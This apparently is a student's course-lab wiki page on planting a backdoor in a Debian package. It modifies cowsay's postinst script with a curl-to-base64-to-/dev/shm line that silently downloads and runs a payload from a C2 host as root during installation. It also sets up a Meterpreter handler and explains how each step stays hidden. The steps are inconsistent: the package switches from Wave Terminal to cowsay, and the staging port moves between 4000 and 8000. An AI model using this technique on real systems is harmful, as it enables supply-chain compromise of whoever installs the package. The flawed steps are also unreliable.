## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-10-%E2%80%90-Linux-Initial-Access)

# Why packages make good cover
Debian packages can carry maintainer scripts that dpkg runs at install time. The postinst script runs after the package files are unpacked, and dpkg -i runs it as root. A modified package therefore executes whatever you place in that script with full privileges on the machine where it is installed. Attackers hide inside legitimate software for exactly this reason. You will take a real application package, add a payload line to its postinst script, and install it on your own container.


Any .deb will do. This walkthrough uses Wave Terminal, waveterm-linux-amd64-0.14.5.deb, because it was the first .deb I found on my workstation while building the lab.

# Obtain a legitimate .deb
<img width="786" height="199" alt="image" src="https://github.com/user-attachments/assets/78fec168-b563-4e43-bb79-27e25f5751da" />

1. Download waveterm on champuser vm: 
<img width="627" height="216" alt="image" src="https://github.com/user-attachments/assets/3f887b0b-1a75-4b60-b5a1-664366710eae" />

# Unpack the package
dpkg-deb -R extracts a package into a plain directory tree with two parts. The DEBIAN/ directory holds the control files and maintainer scripts. Everything else (usr/, opt/, and so on) is the filesystem payload that installs onto the machine.

<img width="791" height="168" alt="image" src="https://github.com/user-attachments/assets/02546560-e213-4a50-910e-bc0bdfd8cee5" />

# Keep the payload silent
<img width="791" height="151" alt="image" src="https://github.com/user-attachments/assets/0290d024-bbf2-448b-a0da-74a6587fbfc1" />

On your C2 host, encode the payload from above so it traverses the network as text, then stage it like any other file. I staged the file as y.b on port 4000; use the name and port of your own staging server.

* Run the below commands to encode the backdoor as base64: 
```
base64 backdoor > y.b
python3 -m http.server 4000
```
<img width="568" height="314" alt="image" src="https://github.com/user-attachments/assets/b7372382-e28f-493e-83e4-d044e6888911" />

* Then on our Meterpreter session started via out champuser@kali box
```
background
set ExitOnSession false
run -j
```

Now back on tcarpenter@ws-21 we can download the .deb package and unpack it
```
apt download cowsay && ls -l *.deb
```

Now we can unpack our .deb file

dpkg-deb -R extracts a package into a plain directory tree with two parts. The DEBIAN/ directory holds the control files and maintainer scripts. Everything else (usr/, opt/, and so on) is the filesystem payload that installs onto the machine.

```
dpkg-deb -R cowsay_3.03+dfsg2-8_all.deb cowsay_mod
ls -l cowsay_mod/DEBIAN/
```

<img width="600" height="207" alt="image" src="https://github.com/user-attachments/assets/ff3f6e8c-4859-4e20-97cc-a0db14dc6b00" />

* Then this is the line that goes into postinst.
```
curl --silent http://192.168.77.60:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 \ 
&
```

<img width="786" height="261" alt="image" src="https://github.com/user-attachments/assets/09f0cb95-b403-4978-81f8-ba386d4d1588" />

* Each piece does one job:
   * `curl --silent http://192.168.77.60:4000/y.b` pulls the base64-encoded payload from your staging server. 192.168.77.60 is your C2 host (your Kali VM), and the 2>/dev/null drops curl's errors.
   * `base64 -d > /dev/shm/runrun` decodes the stream straight into a file. The base64 wrapper keeps a raw binary from ever sitting in a staging directory, and its own errors are dropped too.
   * `/dev/shm` is a tmpfs filesystem. Files there live in memory and vanish on reboot.
   * `chmod +x /dev/shm/runrun` makes the dropped file executable.
   * `>/dev/null 2>&1` hides everything the payload prints. Order matters here: point stdout at /dev/null first, then send stderr to wherever stdout goes. The other way around leaves stderr attached to the terminal.
   * The trailing & backgrounds the entire command chain, so postinst finishes right away while the payload runs quietly behind the installer.

<img width="791" height="194" alt="image" src="https://github.com/user-attachments/assets/736f7926-4a1b-4ee0-8b8b-16f48ebdfd5b" />

### create and modify your postint script
```
cd ~/cowsay_mod/DEBIAN
[ -f postinst ] || printf '#!/bin/sh\n' > postinst
echo 'curl --silent http://192.168.77.60:8000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 &' >> postinst
chmod 0755 postinst
cat postinst
```
<img width="1017" height="161" alt="image" src="https://github.com/user-attachments/assets/2602b614-c104-430e-afd4-1c11ea484f26" />

Now start a python server on champuser@kali
```
python3 -m http.server 4000
```
<img width="551" height="111" alt="image" src="https://github.com/user-attachments/assets/32f1339b-0529-44c4-9c6e-35e64ad58f41" />

* Then on our ws-11 box test to make sure it works
```
curl -s http://192.168.77.60:8000/y.b | wc -c
```
<img width="462" height="99" alt="image" src="https://github.com/user-attachments/assets/f8bc807f-3b7f-49a3-b569-acfdb66c4cea" />

```
cd ~
mv cowsay_3.03+dfsg2-8_all.deb cowsay_3.03+dfsg2-8_all.deb.bk
dpkg-deb -b cowsay_mod cowsay_3.03+dfsg2-8_all.deb
ls -l cowsay_3.03+dfsg2-8_all.deb*

#Running the package 

sudo dpkg -i cowsay_3.03+dfsg2-8_all.deb
```
<img width="652" height="295" alt="image" src="https://github.com/user-attachments/assets/d460b906-4a85-4937-bfb7-a2539d39cdc3" />

# Submission: 
<img width="791" height="109" alt="image" src="https://github.com/user-attachments/assets/91a3dbfd-a767-48c3-922c-80cae4a575d1" />


Now we can unpack our .deb file
dpkg-deb -R extracts a package into a plain directory tree with two parts. The DEBIAN/ directory holds the control files and maintainer scripts. Everything else (usr/, opt/, and so on) is the filesystem payload that installs onto the machine.


https://github.com/user-attachments/assets/1ba5bc5f-d3ce-4318-8b82-579945f3a319


